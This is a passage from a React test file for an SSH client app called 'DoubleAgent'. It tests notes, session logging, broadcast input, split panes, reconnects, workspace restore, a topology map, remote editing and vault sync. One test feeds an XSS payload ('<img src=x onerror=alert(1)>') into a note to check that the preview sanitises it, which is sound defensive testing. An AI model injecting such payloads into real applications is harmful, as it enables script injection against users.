    const bodyInput = screen.getByLabelText('Note markdown editor');
    fireEvent.change(bodyInput, {
      target: {
        value: '# BGP Peering\n- [ ] Verify AS65001 neighbor\n<img src=x onerror=alert(1)>',
      },
    });

    // Link note to Core Router host
    const hostLinkSelect = screen.getByLabelText('Link note to host');
    const hostOptions = within(hostLinkSelect).getAllByRole('option');
    const coreRouterOpt = hostOptions.find((o) => o.textContent?.includes('Core Router'));
    if (coreRouterOpt) {
      fireEvent.change(hostLinkSelect, {
        target: { value: (coreRouterOpt as HTMLOptionElement).value },
      });
    }

    fireEvent.click(screen.getByRole('button', { name: /Save Note/i }));

    // Verify safe Markdown preview renders heading and literal HTML text without injecting an <img> tag
    expect(screen.getByRole('heading', { name: 'BGP Peering' })).toBeInTheDocument();
    expect(notesDialog.querySelector('img')).toBeNull();

    // Close Notes Modal
    fireEvent.click(screen.getByRole('button', { name: 'Close Notes' }));

    // 5. Connect to Core Router and toggle the in-session Host Notes Drawer
    fireEvent.click(screen.getByRole('button', { name: 'Connect' }));
    const drawerBtn = await screen.findByRole('button', { name: /Toggle Host Notes for Core Router/i });
    fireEvent.click(drawerBtn);

    const drawer = await screen.findByRole('complementary', { name: 'Host Documentation Drawer' });
    expect(drawer).toBeInTheDocument();
    expect(within(drawer).getAllByText(/BGP Runbook/i).length).toBeGreaterThan(0);

    // 5b. Pin notes as a horizontal split view from drawer
    const pinSplitBtn = within(drawer).getByRole('button', { name: 'Pin Notes as Split View' });
    fireEvent.click(pinSplitBtn);

    // Notes split pane appears alongside the active terminal rendering the clean Host Notes Drawer
    const splitNotesPane = await screen.findByLabelText(/Notes Pane Notes: Core Router/i);
    expect(splitNotesPane).toBeInTheDocument();
    expect(within(splitNotesPane).getByRole('button', { name: /Open Full Notes/i })).toBeInTheDocument();
    expect(within(splitNotesPane).getAllByText(/BGP Runbook/i).length).toBeGreaterThan(0);

    // Close the split notes pane
    const closeNotesSplitBtn = within(splitNotesPane).getByRole('button', { name: /Close Notes Pane/i });
    fireEvent.click(closeNotesSplitBtn);
    expect(screen.queryByLabelText(/Notes Pane Notes: Core Router/i)).toBeNull();

    // 6. Re-open full Notes Manager from Intel & Keys menu
    fireEvent.click(screen.getByRole('button', { name: /Intel & Keys/i }));
    fireEvent.click(screen.getByRole('menuitem', { name: /Host Notes & Docs/i }));

    expect(await screen.findByRole('dialog', { name: 'Host Notes & Documentation' })).toBeInTheDocument();
    expect(await screen.findByText('BGP Runbook')).toBeInTheDocument();
  }, 15000);

  it('manages Session Logging per host and per session with timestamped transcripts and password-echo redaction (F-21)', async () => {
    render(<App initialLocked={false} />);

    // 1. Create a host with Session Logging enabled by default (F-21)
    fireEvent.click(screen.getByRole('button', { name: /\+ Host/i }));
    fireEvent.change(screen.getByLabelText('Host Label'), { target: { value: 'Audit Bastion' } });
    fireEvent.change(screen.getByLabelText('Host IP or Hostname'), { target: { value: '10.90.0.10' } });

    const enableLoggingCheckbox = screen.getByLabelText('Enable Host Session Logging');
    fireEvent.click(enableLoggingCheckbox);
    expect(enableLoggingCheckbox).toBeChecked();

    fireEvent.click(screen.getByRole('button', { name: 'Save Host' }));
    expect(await screen.findByText('Audit Bastion')).toBeInTheDocument();

    // 2. Connect to Audit Bastion — session logging should automatically start (⏺ REC)
    fireEvent.click(screen.getByRole('button', { name: 'Connect' }));
    const recBtn = await screen.findByRole('button', { name: /Toggle Session Logging for Audit Bastion/i });
    expect(recBtn).toHaveTextContent('REC');
    expect(recBtn).toHaveClass('recording');

    // 3. Toggle session logging off and back on from the terminal pane header
    fireEvent.click(recBtn);
    expect(recBtn).toHaveTextContent('Log');
    expect(recBtn).not.toHaveClass('recording');

    fireEvent.click(recBtn);
    expect(recBtn).toHaveTextContent('REC');

    // 4. Open Session Logs & Recordings via Intel & Keys -> Session Logs & Recordings (F-21)
    fireEvent.click(screen.getByRole('button', { name: /Intel & Keys/i }));
    fireEvent.click(screen.getByRole('menuitem', { name: /Session Logs & Recordings/i }));

    const logsDialog = await screen.findByRole('dialog', { name: 'Session Logs & Recordings' });
    expect(logsDialog).toBeInTheDocument();

    // Verify transcript viewer shows timestamped lines & password-echo suppression notice
    expect(await within(logsDialog).findByText(/PASSWORD ECHO SUPPRESSED/i)).toBeInTheDocument();

    // Filter transcript lines inside viewer
    const lineFilterInput = within(logsDialog).getByLabelText('Search in Transcript');
    fireEvent.change(lineFilterInput, { target: { value: 'PASSWORD ECHO' } });
    expect(within(logsDialog).getByText(/PASSWORD ECHO SUPPRESSED/i)).toBeInTheDocument();

    // Close Session Logs modal
    fireEvent.click(within(logsDialog).getByRole('button', { name: 'Close Session Logs' }));
    expect(screen.queryByRole('dialog', { name: 'Session Logs & Recordings' })).not.toBeInTheDocument();
  });

  it('supports Broadcast / Multi-Execution Input across split panes with glowing visual indicators and disarm controls (F-26)', async () => {
    render(<App initialLocked={false} />);

    // 1. Create a host and connect to open a terminal tab
    fireEvent.click(screen.getByRole('button', { name: /\+ Host/i }));
    fireEvent.change(screen.getByLabelText('Host Label'), { target: { value: 'Cluster Node' } });
    fireEvent.change(screen.getByLabelText('Host IP or Hostname'), { target: { value: '10.10.1.1' } });
    fireEvent.click(screen.getByRole('button', { name: 'Save Host' }));
    expect(await screen.findByText('Cluster Node')).toBeInTheDocument();

    fireEvent.click(screen.getByRole('button', { name: 'Connect' }));
    const pane1 = await screen.findByLabelText('Pane Cluster Node');
    expect(pane1).toBeInTheDocument();

    // 2. Split pane horizontally: creates second split pane
    fireEvent.click(screen.getByRole('button', { name: 'Split Horizontal' }));
    const pane2 = await screen.findByLabelText('Pane Cluster Node (H-Split #2)');
    expect(pane2).toBeInTheDocument();

    // 3. Toggle Broadcast Input via Alt+B shortcut
    fireEvent.keyDown(window, { key: 'b', altKey: true });

    // 4. Verify Broadcast status pill is in the bottom bar (not in top header)
    const broadcastStatusPill = await screen.findByRole('status', { name: 'Broadcast Input Mode Active' });
    expect(broadcastStatusPill).toBeInTheDocument();
    expect(broadcastStatusPill).toHaveTextContent(/BROADCAST \(2 sessions\)/i);
    const topHeader = document.querySelector('header.app-header');
    expect(topHeader).not.toBeNull();
    expect(within(topHeader as HTMLElement).queryByRole('status', { name: 'Broadcast Input Mode Active' })).not.toBeInTheDocument();

    // 5. Verify glowing indicators and badges on both participating panes
    const currentPane1 = screen.getByLabelText('Pane Cluster Node');
    const currentPane2 = screen.getByLabelText('Pane Cluster Node (H-Split #2)');
    expect(currentPane1).toHaveClass('is-broadcasting');
    expect(currentPane2).toHaveClass('is-broadcasting');
    expect(within(currentPane1).getByText('BROADCAST')).toBeInTheDocument();
    expect(within(currentPane2).getByText('BROADCAST')).toBeInTheDocument();

    const castBtn1 = within(currentPane1).getByRole('button', { name: /Toggle Broadcast for Cluster Node/i });
    const castBtn2 = within(currentPane2).getByRole('button', { name: /Toggle Broadcast for Cluster Node \(H-Split #2\)/i });
    expect(castBtn1).toHaveTextContent('ACTIVE');
    expect(castBtn2).toHaveTextContent('ACTIVE');

    // 6. Test custom pane selection: toggle off pane2 from broadcast group
    fireEvent.click(castBtn2);
    expect(castBtn2).toHaveTextContent('Cast');
    expect(screen.getByLabelText('Pane Cluster Node (H-Split #2)')).not.toHaveClass('is-broadcasting');
    expect(screen.getByLabelText('Pane Cluster Node')).toHaveClass('is-broadcasting');
    expect(broadcastStatusPill).toHaveTextContent(/BROADCAST \(1 sessions\)/i);

    // Re-include pane2 into broadcast group
    fireEvent.click(castBtn2);
    expect(castBtn2).toHaveTextContent('ACTIVE');
    expect(screen.getByLabelText('Pane Cluster Node (H-Split #2)')).toHaveClass('is-broadcasting');
    expect(broadcastStatusPill).toHaveTextContent(/BROADCAST \(2 sessions\)/i);

    // 7. Test Disarm via status pill Disarm button
    const disarmBtn = within(broadcastStatusPill).getByRole('button', { name: 'Disarm Broadcast Mode' });
    fireEvent.click(disarmBtn);
    expect(screen.queryByRole('status', { name: 'Broadcast Input Mode Active' })).not.toBeInTheDocument();
    expect(screen.getByLabelText('Pane Cluster Node')).not.toHaveClass('is-broadcasting');
    expect(screen.getByLabelText('Pane Cluster Node (H-Split #2)')).not.toHaveClass('is-broadcasting');

    // 8. Test Toggle via Alt+B & Disarm via Escape key
    fireEvent.keyDown(window, { key: 'b', altKey: true });

    expect(await screen.findByRole('status', { name: 'Broadcast Input Mode Active' })).toBeInTheDocument();
    expect(screen.getByLabelText('Pane Cluster Node')).toHaveClass('is-broadcasting');

    // Press Escape key -> disarms broadcast mode
    fireEvent.keyDown(window, { key: 'Escape' });
    expect(screen.queryByRole('status', { name: 'Broadcast Input Mode Active' })).not.toBeInTheDocument();
  });

  it('supports multi-host side-by-side splits, snap drag-and-drop rearranging, resizable panes, and dockable widgets (F-08)', async () => {
    render(<App initialLocked={false} />);

    // 1. Create two different hosts: Node Alpha and Node Beta
    fireEvent.click(screen.getByRole('button', { name: /\+ Host/i }));
    fireEvent.change(screen.getByLabelText('Host Label'), { target: { value: 'Node Alpha' } });
    fireEvent.change(screen.getByLabelText('Host IP or Hostname'), { target: { value: '10.20.0.1' } });
    fireEvent.click(screen.getByRole('button', { name: 'Save Host' }));
    expect(await screen.findByText('Node Alpha')).toBeInTheDocument();

    fireEvent.click(screen.getByRole('button', { name: /\+ Host/i }));
    fireEvent.change(screen.getByLabelText('Host Label'), { target: { value: 'Node Beta' } });
    fireEvent.change(screen.getByLabelText('Host IP or Hostname'), { target: { value: '10.20.0.2' } });
    fireEvent.click(screen.getByRole('button', { name: 'Save Host' }));
    expect(await screen.findByText('Node Beta')).toBeInTheDocument();

    // 2. Connect to Node Alpha first
    const connectButtons = screen.getAllByRole('button', { name: 'Connect' });
    fireEvent.click(connectButtons[0]);
    expect(await screen.findByLabelText('Pane Node Alpha')).toBeInTheDocument();

    // 3. Click "Split Connect Node Beta" (⬌) to open Node Beta side-by-side in the same view
    fireEvent.click(screen.getByRole('button', { name: 'Split Connect Node Beta' }));
    expect(await screen.findByLabelText('Pane Node Beta')).toBeInTheDocument();
    expect(screen.getByLabelText('Pane Node Alpha')).toBeInTheDocument();

    // 4. Verify interactive split resizer bar exists and supports double-click equalize
    const resizer = screen.getByRole('separator', { name: /Resize Split horizontal 1/i });
    expect(resizer).toBeInTheDocument();
    fireEvent.doubleClick(resizer);

    // 5. Open "+ Add to View" menu and dock the 2FA / TOTP Authenticator into the split view
    fireEvent.click(screen.getByRole('button', { name: 'Add to View' }));
    expect(screen.getByRole('menu', { name: 'Add to Workspace View Menu' })).toBeInTheDocument();
    fireEvent.click(screen.getByRole('menuitem', { name: /2FA \/ TOTP/i }));
    expect(await screen.findByLabelText('Pane 2FA / TOTP Authenticator')).toBeInTheDocument();
    expect(screen.getByRole('region', { name: 'Docked TOTP Authenticator' })).toBeInTheDocument();

    // 6. Test drag-and-drop pane rearrangement via Snap Compass (Swap Node Beta with Node Alpha)
    const betaPane = screen.getByLabelText('Pane Node Beta');
    const betaHeader = betaPane.querySelector('.split-pane-header');
    expect(betaHeader).not.toBeNull();
    if (betaHeader) {
      fireEvent.dragStart(betaHeader, {
        dataTransfer: { setData: () => { }, effectAllowed: 'move' },
      });
    }

    // While dragging, Snap Compass buttons appear on other panes
    const swapBtn = await screen.findByRole('button', { name: 'Swap with Node Alpha' });
    fireEvent.click(swapBtn);
    expect(screen.getByLabelText('Pane Node Alpha')).toBeInTheDocument();
    expect(screen.getByLabelText('Pane Node Beta')).toBeInTheDocument();

    // 7. Test Undock Pane to standalone Tab via 📤 button
    fireEvent.click(screen.getByRole('button', { name: 'Undock Pane Node Beta' }));
    // Node Beta is now its own tab and the active tab
    expect(await screen.findByLabelText('Pane Node Beta')).toBeInTheDocument();

    // 8. Test opening a blank "New Connection" split out of thin air and launching a shell inside it
    fireEvent.click(screen.getByRole('button', { name: 'New Connection Split' }));
    const launcherPane = await screen.findByLabelText('Pane New Connection');
    expect(launcherPane).toBeInTheDocument();
    expect(screen.getByLabelText('Host Address')).toBeInTheDocument();

    // Verify Direct SSH connection supports SSH Key authentication from Keychain
    const keyAuthBtn = within(launcherPane).getByRole('button', { name: /^SSH Key$/i });
    fireEvent.click(keyAuthBtn);
    expect(within(launcherPane).getByLabelText('SSH Key')).toBeInTheDocument();

    // Switch back to password
    fireEvent.click(within(launcherPane).getByRole('button', { name: /^Password$/i }));
    expect(within(launcherPane).getByLabelText('Password')).toBeInTheDocument();

    fireEvent.click(screen.getByRole('button', { name: /PowerShell/i }));
    expect(await screen.findByLabelText('Pane Local (PowerShell)')).toBeInTheDocument();
    expect(screen.queryByLabelText('Pane New Connection')).not.toBeInTheDocument();
  }, 15000);

  it('handles unexpected session drop with Auto-Reconnect exponential backoff countdown and HUD controls (F-27)', async () => {
    const runtimeListeners = new Map<string, (payload: unknown) => void>();
    (window as unknown as { runtime?: { EventsOn: (ev: string, cb: (data: unknown) => void) => () => void } }).runtime = {
      EventsOn: (ev: string, cb: (data: unknown) => void) => {
        runtimeListeners.set(ev, cb);
        return () => {
          runtimeListeners.delete(ev);
        };
      },
    };

    let connectSavedHostCalledWith = '';
    (window as unknown as { go?: unknown }).go = {
      main: {
        App: {
          HealthCheck: async () => ({
            name: 'DoubleAgent',
            version: '0.1.0',
            milestone: 'M1-4',
            vaultLocked: false,
            vaultInitialized: true,
            passwordless: true,
            quickUnlockReady: false,
          }),
          GetVaultSummary: async () => ({
            groups: [],
            hosts: [
              {
                id: 'host-gateway-1',
                label: 'Gateway Core',
                address: '172.16.0.1',
                effectivePort: 22,
                effectiveUser: 'root',
                groupId: '',
                identityId: '',
                tags: [],
                color: '',
                favorite: false,
              },
            ],
            identities: [],
            keys: [],
            proxyProfiles: [],
          }),
          ConnectSavedHost: async (hId: string) => {
            connectSavedHostCalledWith = hId;
            return 'sess-reconnected-42';
          },
          SaveHost: async () => { },
        },
      },
    };

    try {
      render(<App initialLocked={false} />);

      // 1. Connect to Gateway Core
      expect(await screen.findByText('Gateway Core')).toBeInTheDocument();
      fireEvent.click(screen.getByRole('button', { name: 'Connect' }));
      const pane = await screen.findByLabelText('Pane Gateway Core');
      expect(pane).toBeInTheDocument();

      // 2. Simulate unexpected session exit (e.g. connection reset by peer)
      const exitCb = runtimeListeners.get('terminal:exit');
      expect(exitCb).toBeDefined();
      exitCb?.({
        sessionId: 'sess-reconnected-42',
        reason: 'connection reset by peer',
      });

      // 3. Verify reconnect badge in pane header and reconnect HUD overlay
      const badge = await screen.findByTitle('Auto-reconnect active');
      expect(badge).toBeInTheDocument();
      expect(badge).toHaveTextContent(/RECONNECTING/i);

      const overlay = await screen.findByRole('alert', { name: /Reconnect overlay for Gateway Core/i });
      expect(overlay).toBeInTheDocument();
      expect(within(overlay).getByText(/Connection Dropped/i)).toBeInTheDocument();
      expect(within(overlay).getByText(/connection reset by peer/i)).toBeInTheDocument();
      expect(within(overlay).getByText(/Reconnecting to/i)).toBeInTheDocument();

      // 4. Click "Reconnect Now" button
      const reconnectNowBtn = within(overlay).getByRole('button', { name: 'Reconnect Now' });
      fireEvent.click(reconnectNowBtn);

      // Verify it called ConnectSavedHost and reconnected
      expect(connectSavedHostCalledWith).toBe('host-gateway-1');
      await waitFor(() => {
        expect(screen.queryByRole('alert', { name: /Reconnect overlay for Gateway Core/i })).not.toBeInTheDocument();
      });

      // 5. Test manual Reconnect Cancellation via Cancel button
      // Drop session again
      exitCb?.({
        sessionId: 'sess-reconnected-42',
        reason: 'remote host closed connection',
      });
      const overlay2 = await screen.findByRole('alert', { name: /Reconnect overlay for Gateway Core/i });
      expect(overlay2).toBeInTheDocument();

      const cancelBtn = within(overlay2).getByRole('button', { name: 'Cancel' });
      fireEvent.click(cancelBtn);

      // Overlay is dismissed, timer is cancelled
      await waitFor(() => {
        expect(screen.queryByRole('alert', { name: /Reconnect overlay for Gateway Core/i })).not.toBeInTheDocument();
      });
    } finally {
      delete (window as unknown as { go?: unknown }).go;
      delete (window as unknown as { runtime?: unknown }).runtime;
    }
  });

  it('restores workspace tabs and split hierarchies from workspace.json and provides F-27 settings (F-27)', async () => {
    (window as unknown as { go?: unknown }).go = {
      main: {
        App: {
          HealthCheck: async () => ({
            name: 'DoubleAgent',
            version: '0.1.0',
            milestone: 'M1-4',
            vaultLocked: false,
            vaultInitialized: true,
            passwordless: true,
            quickUnlockReady: false,
          }),
          GetVaultSummary: async () => ({
            groups: [],
            hosts: [
              {
                id: 'host-restored-id',
                label: 'Restored Server',
                address: '10.0.0.50',
                effectivePort: 22,
                effectiveUser: 'admin',
                groupId: '',
                identityId: '',
                tags: [],
                color: '#2dd4bf',
                favorite: false,
              },
            ],
            identities: [],
            keys: [],
            proxyProfiles: [],
          }),
          LoadWorkspace: async () => ({
            version: 1,
            activeTabId: 'restored-tab-1',
            autoRestore: true,
            tabs: [
              {
                id: 'restored-tab-1',
                title: 'Restored Server',
                hostId: 'host-restored-id',
                color: '#2dd4bf',
                tabType: 'terminal',
                activePaneId: 'restored-pane-1',
                rootNode: {
                  type: 'pane',
                  id: 'restored-pane-1',
                  sessionId: 'restored-sess-1',
                  hostId: 'host-restored-id',
                  title: 'Restored Server',
                },
              },
            ],
          }),
          SaveWorkspace: async () => { },
          ConnectSavedHost: async () => 'sess-rehydrated-1',
        },
      },
    };

    try {
      render(<App initialLocked={false} initialSettings={{ sessionRestoreEnabled: true }} />);

      // 1. Verify workspace layout restored from workspace.json
      expect(await screen.findByRole('tab', { name: /Restored Server/i })).toBeInTheDocument();
      const restoredPane = await screen.findByLabelText('Pane Restored Server');
      expect(restoredPane).toBeInTheDocument();

      // 2. Verify standby overlay for restored session
      const standbyOverlay = await screen.findByRole('status', { name: /Restored session for Restored Server/i });
      expect(standbyOverlay).toBeInTheDocument();
      expect(within(standbyOverlay).getByText(/Session Restored/i)).toBeInTheDocument();

      // 3. Click "Connect Session" to activate the restored pane
      const connectSessionBtn = within(standbyOverlay).getByRole('button', { name: 'Connect Session' });
      fireEvent.click(connectSessionBtn);
      await waitFor(() => {
        expect(screen.queryByRole('status', { name: /Restored session for Restored Server/i })).not.toBeInTheDocument();
      });

      // 4. Open Settings (Ctrl+,) and verify Connection & Session Restore options
      fireEvent.keyDown(window, { key: ',', ctrlKey: true });
      expect(await screen.findByRole('dialog', { name: 'Global Settings' })).toBeInTheDocument();

      const autoReconnectCheck = screen.getByLabelText('Auto-Reconnect');
      expect(autoReconnectCheck).toBeChecked();
      const sessionRestoreCheck = screen.getByLabelText('Workspace Session Restore');
      expect(sessionRestoreCheck).toBeChecked();
      const maxAttemptsSelect = screen.getByLabelText('Max Reconnect Attempts');
      expect(maxAttemptsSelect).toHaveValue('5');

      // Toggle session restore and close settings
      fireEvent.click(sessionRestoreCheck);
      expect(sessionRestoreCheck).not.toBeChecked();
      fireEvent.click(screen.getByRole('button', { name: /^Close$/i }));
    } finally {
      delete (window as unknown as { go?: unknown }).go;
    }
  });

  it('visualizes hosts, subnets, jump chains, and tunnels in Interactive Network Topology Map and supports docking and Steuerpult (F-37)', async () => {
    (window as unknown as { go: unknown }).go = {
      main: {
        App: {
          HealthCheck: async () => ({
            name: 'DoubleAgent',
            version: '0.1.0',
            milestone: 'M1-4',
            vaultLocked: false,
            vaultInitialized: true,
            passwordless: true,
            quickUnlockReady: false,
          }),
          GetVaultSummary: async () => ({
            initialized: true,
            locked: false,
            passwordless: true,
            hosts: [
              {
                id: 'host-bastion-1',
                label: 'Bastion-Alpha',
                address: '10.0.1.5',
                effectivePort: 22,
                effectiveUser: 'admin',
                groupId: 'grp-infra',
                identityId: 'id-key',
                tags: ['bastion', 'dmz'],
                color: '#f59e0b',
                favorite: true,
                keepaliveSecs: 30,
              },
              {
                id: 'host-internal-db',
                label: 'Internal-Postgres',
                address: '10.0.2.10',
                effectivePort: 5432,
                effectiveUser: 'postgres',
                groupId: 'grp-infra',
                identityId: 'id-key',
                tags: ['database', 'prod'],
                color: '#10b981',
                favorite: false,
                keepaliveSecs: 30,
                jumpChain: ['host-bastion-1'],
              },
            ],
            groups: [
              {
                id: 'grp-infra',
                name: 'Infrastructure',
                color: '#38bdf8',
                defaultSettings: { port: 22, username: 'root' },
              },
            ],
            identities: [],
            sshKeys: [],
            snippets: [],
            tunnels: [],
            proxies: [],
          }),
          GetForwardRules: async () => [],
          GetActiveTunnels: async () => [
            {
              id: 'tun-live-1',
              ruleId: 'rule-db',
              sessionId: 'sess-bastion',
              hostId: 'host-internal-db',
              type: 'L',
              bindAddress: '127.0.0.1',
              bindPort: 5433,
              targetHost: '10.0.2.10',
              targetPort: 5432,
              status: 'active',
              bytesIn: 4096,
              bytesOut: 8192,
              activeConns: 2,
            },
          ],
          GetNotes: async () => [],
          ConnectSavedHost: async () => 'sess-connected-f37',
        },
      },
    };

    try {
      render(<App initialLocked={false} />);

      // Wait for vault to load hosts and labels in sidebar
      expect((await screen.findAllByText('Internal-Postgres')).length).toBeGreaterThan(0);

      // 1. Open View dropdown and launch Network Topology Map tab
      const toolsMenuBtn = await screen.findByRole('button', { name: /^View/i });
      fireEvent.click(toolsMenuBtn);
      const openMapBtn = await screen.findByText(/Interactive Network Topology Map/i);
      expect(openMapBtn).toBeInTheDocument();
      fireEvent.click(openMapBtn);

      // 2. Verify Network Topology Map region rendered
      const mapRegion = await screen.findByRole('region', { name: 'Network Topology Map' });
      expect(mapRegion).toBeInTheDocument();

      // 3. Verify Steuerpult HUD telemetry counters (Hosts, Subnets, Tunnels, Jumps)
      expect(within(mapRegion).getByText('All (2)')).toBeInTheDocument();
      expect(within(mapRegion).getAllByText(/Tunnels \(1\)/i).length).toBeGreaterThan(0);
      expect(within(mapRegion).getByText('Hosts')).toBeInTheDocument();
      expect(within(mapRegion).getByText('Subnets')).toBeInTheDocument();

      // 4. Verify Nodes on the map: Client node, Bastion host, and Target DB
      expect(within(mapRegion).getByText('DoubleAgent Client')).toBeInTheDocument();
      expect(within(mapRegion).getByText('Internal-Postgres')).toBeInTheDocument();

      // 5. Verify Filter and Search in Steuerpult
      const searchInput = within(mapRegion).getByPlaceholderText('Filter hosts, IPs, tags...');
      fireEvent.change(searchInput, { target: { value: 'Postgres' } });
      expect(within(mapRegion).getByText('Internal-Postgres')).toBeInTheDocument();
      expect(within(mapRegion).queryByText('Bastion-Alpha')).not.toBeInTheDocument();

      // Clear search
      fireEvent.change(searchInput, { target: { value: '' } });
      expect(within(mapRegion).getByText('Bastion-Alpha')).toBeInTheDocument();

      // 6. Test Layout Switcher (Hierarchical -> Subnet Clusters -> Grid)
      const layoutSelect = within(mapRegion).getByRole('combobox', { name: 'Layout Mode' });
      fireEvent.change(layoutSelect, { target: { value: 'subnets' } });
      expect(layoutSelect).toHaveValue('subnets');
      fireEvent.change(layoutSelect, { target: { value: 'grid' } });
      expect(layoutSelect).toHaveValue('grid');

      // 7. Verify Visual Legend is present at bottom
      expect(within(mapRegion).getByText('Direct SSH Connection')).toBeInTheDocument();
      expect(within(mapRegion).getByText('Multi-Hop Jump Chain')).toBeInTheDocument();
      expect(within(mapRegion).getByText('Active Forward Tunnel')).toBeInTheDocument();

      // 8. Test docking Network Map into a split pane via + Add to View
      // Open New Connection split from View menu
      const appNav = screen.getByRole('navigation', { name: 'Application Menu' });
      const viewMenuBtn = within(appNav).getByRole('button', { name: /View/i });
      fireEvent.click(viewMenuBtn);
      const newSplitMenuItem = await screen.findByRole('menuitem', { name: /New Connection Split/i });
      fireEvent.click(newSplitMenuItem);

      const addToViewBtn = await screen.findByRole('button', { name: 'Add to View' });
      fireEvent.click(addToViewBtn);

      const dockMapBtn = await screen.findByRole('menuitem', { name: /Network Map/i });
      expect(dockMapBtn).toBeInTheDocument();
      fireEvent.click(dockMapBtn);

      expect(await screen.findByLabelText(/Network Map Pane Network Topology Map/i)).toBeInTheDocument();
    } finally {
      delete (window as unknown as { go?: unknown }).go;
    }
  });

  it('supports Remote File Edit with auto-upload, external editor, and parallel conflict detection HUD (F-28)', async () => {
    let mockContent = 'server {\n  listen 80;\n  server_name localhost;\n}\n';
    let saveCount = 0;
    let forceUsed = false;
    let simulateConflict = false;
    let externalEditorOpened = false;

    const mockSession: RemoteEditSession = {
      id: 'edit-sess-test-1',
      sessionId: 'ssh-sess-1',
      remotePath: '/etc/nginx/nginx.conf',
      localPath: '/tmp/test/nginx.conf',
      filename: 'nginx.conf',
      initialModTime: 1700000000,
      initialSize: 52,
      initialHash: 'abcdef012345',
      status: 'active',
      lastUploadedAt: 0,
      hasConflict: false,
    };

    const mockApi = {
      GetRemoteEditContent: async (editId: string) => {
        void editId;
        return mockContent;
      },
      SaveRemoteEditContent: async (editId: string, newContent: string, force: boolean) => {
        void editId;
        saveCount++;
        forceUsed = force;
        if (simulateConflict && !force) {
          return {
            success: false,
            conflict: true,
            remoteModTime: 1700000500,
            remoteSize: 85,
            message: 'Remote file was modified on server by another process.',
          };
        }
        mockContent = newContent;
        return {
          success: true,
          conflict: false,
          remoteModTime: 1700000100,
          remoteSize: newContent.length,
          message: 'Saved and uploaded.',
        };
      },
      CheckRemoteConflict: async (editId: string) => {
        void editId;
        if (simulateConflict) {
          return {
            hasConflict: true,
            remotePath: '/etc/nginx/nginx.conf',
            initialModTime: 1700000000,
            remoteModTime: 1700000500,
            initialSize: 52,
            remoteSize: 85,
            message: 'Server modification detected.',
          };
        }
        return {
          hasConflict: false,
          remotePath: '/etc/nginx/nginx.conf',
          initialModTime: 1700000000,
          remoteModTime: 1700000000,
          initialSize: 52,
          remoteSize: 52,
          message: 'In sync.',
        };
      },
      OpenExternalEditor: async (editId: string) => {
        void editId;
        externalEditorOpened = true;
      },
      CloseRemoteEdit: async (editId: string) => {
        void editId;
      },
    };

    const onSavedMock = vi.fn();
    const onCloseMock = vi.fn();

    render(
      <RemoteEditorView
        editSession={mockSession}
        hostLabel="Production-Server"
        api={mockApi}
        onSaved={onSavedMock}
        onClose={onCloseMock}
      />
    );

    // 1. Verify initial file load and telemetry header
    expect(await screen.findByText('nginx.conf')).toBeInTheDocument();
    expect(screen.getByText('/etc/nginx/nginx.conf')).toBeInTheDocument();
    expect(screen.getByText(/Production-Server/i)).toBeInTheDocument();
    expect(screen.getByText('Synced')).toBeInTheDocument();

    const textarea = screen.getByLabelText(/Remote file content for nginx.conf/i) as HTMLTextAreaElement;
    expect(textarea.value).toBe(mockContent);

    // 2. Modify content in editor
    fireEvent.change(textarea, { target: { value: 'server {\n  listen 443 ssl;\n}\n' } });
    expect(await screen.findByText('Unsaved')).toBeInTheDocument();

    // 3. Save modified content
    const saveBtn = screen.getByRole('button', { name: /Save Remote \(Ctrl\+S\)/i });
    fireEvent.click(saveBtn);

    await waitFor(() => {
      expect(saveCount).toBe(1);
      expect(forceUsed).toBe(false);
      expect(mockContent).toContain('listen 443 ssl');
      expect(onSavedMock).toHaveBeenCalled();
    });

    // 4. Test External Editor button
    const extBtn = screen.getByRole('button', { name: /Open in Local Editor/i });
    fireEvent.click(extBtn);
    expect(externalEditorOpened).toBe(true);

    // 5. Test Parallel Conflict Detection (F-28)
    simulateConflict = true;
    fireEvent.change(textarea, { target: { value: 'server {\n  listen 8080;\n}\n' } });
    fireEvent.click(saveBtn);

    // Verify Conflict Modal appears with warnings and actions
    expect(await screen.findByText(/Parallel Conflict Detected!/i)).toBeInTheDocument();
    expect(screen.getByText(/The file on the remote server was modified after you opened it/i)).toBeInTheDocument();

    const forceBtn = screen.getByRole('button', { name: /Overwrite Remote \(Force Upload\)/i });
    const reloadBtn = screen.getByRole('button', { name: /Discard Local & Reload/i });
    const keepBtn = screen.getByRole('button', { name: /Cancel \/ Keep Local Unsaved/i });

    expect(forceBtn).toBeInTheDocument();
    expect(reloadBtn).toBeInTheDocument();
    expect(keepBtn).toBeInTheDocument();

    // Test Force Overwrite
    fireEvent.click(forceBtn);
    await waitFor(() => {
      expect(forceUsed).toBe(true);
      expect(screen.queryByText(/PARALLEL CONFLICT DETECTED/i)).not.toBeInTheDocument();
    });

    // 6. Test Close
    const closeBtn = screen.getByRole('button', { name: /Close Remote Editor/i });
    fireEvent.click(closeBtn);
    expect(onCloseMock).toHaveBeenCalled();
  });

  it('supports Encrypted Vault File Sync, cloud conflict detection, smart 3-way merge, and storage relocation (F-29)', async () => {
    let relocatedPath = '';
    let resolvedMap: Record<string, string> = {};
    let cleanupFileCalled = false;

    const mockSyncInfo = {
      filePath: 'C:\\Users\\User\\.doubleagent\\doubleagent.vault',
      fileSize: 4096,
      lastModified: Date.now() - 60000,
      status: 'synced' as const,
      syncConflictFiles: ['C:\\Users\\User\\.doubleagent\\doubleagent.sync-conflict-20261110.vault'],
      detectedConflict: false,
      conflictCount: 0,
    };

    const mockConflictReport = {
      hasConflicts: true,
      autoMerged: 2,
      conflicts: [
        {
          id: 'host-1',
          type: 'host',
          label: 'Ares Prod Server',
          localSummary: '192.168.1.100:22 (deploy)',
          remoteSummary: '192.168.1.100:2222 (root)',
        },
      ],
    };

    const mockApi = {
      GetVaultSyncInfo: async () => mockSyncInfo,
      CheckVaultSyncStatus: async () => mockSyncInfo,
      RelocateVaultFile: async (targetPath: string) => {
        relocatedPath = targetPath;
      },
      ScanSyncConflictFiles: async () => mockSyncInfo.syncConflictFiles || [],
      MergeExternalVaultFile: async () => mockConflictReport,
      ResolveVaultConflicts: async (resolutions: Record<string, string>, cleanup: boolean) => {
        resolvedMap = resolutions;
        cleanupFileCalled = cleanup;
      },
      GetVaultHosts: async () => [],
      GetVaultGroups: async () => [],
      GetVaultIdentities: async () => [],
      GetForwardRules: async () => [],
      GetActiveTunnels: async () => [],
    };

    (window as unknown as { go?: { main?: { App?: typeof mockApi } } }).go = {
      main: { App: mockApi },
    };

    try {
      render(<App />);

      // 1. Open Settings modal -> Storage & Sync
      fireEvent.click(screen.getByRole('button', { name: /Settings/i }));
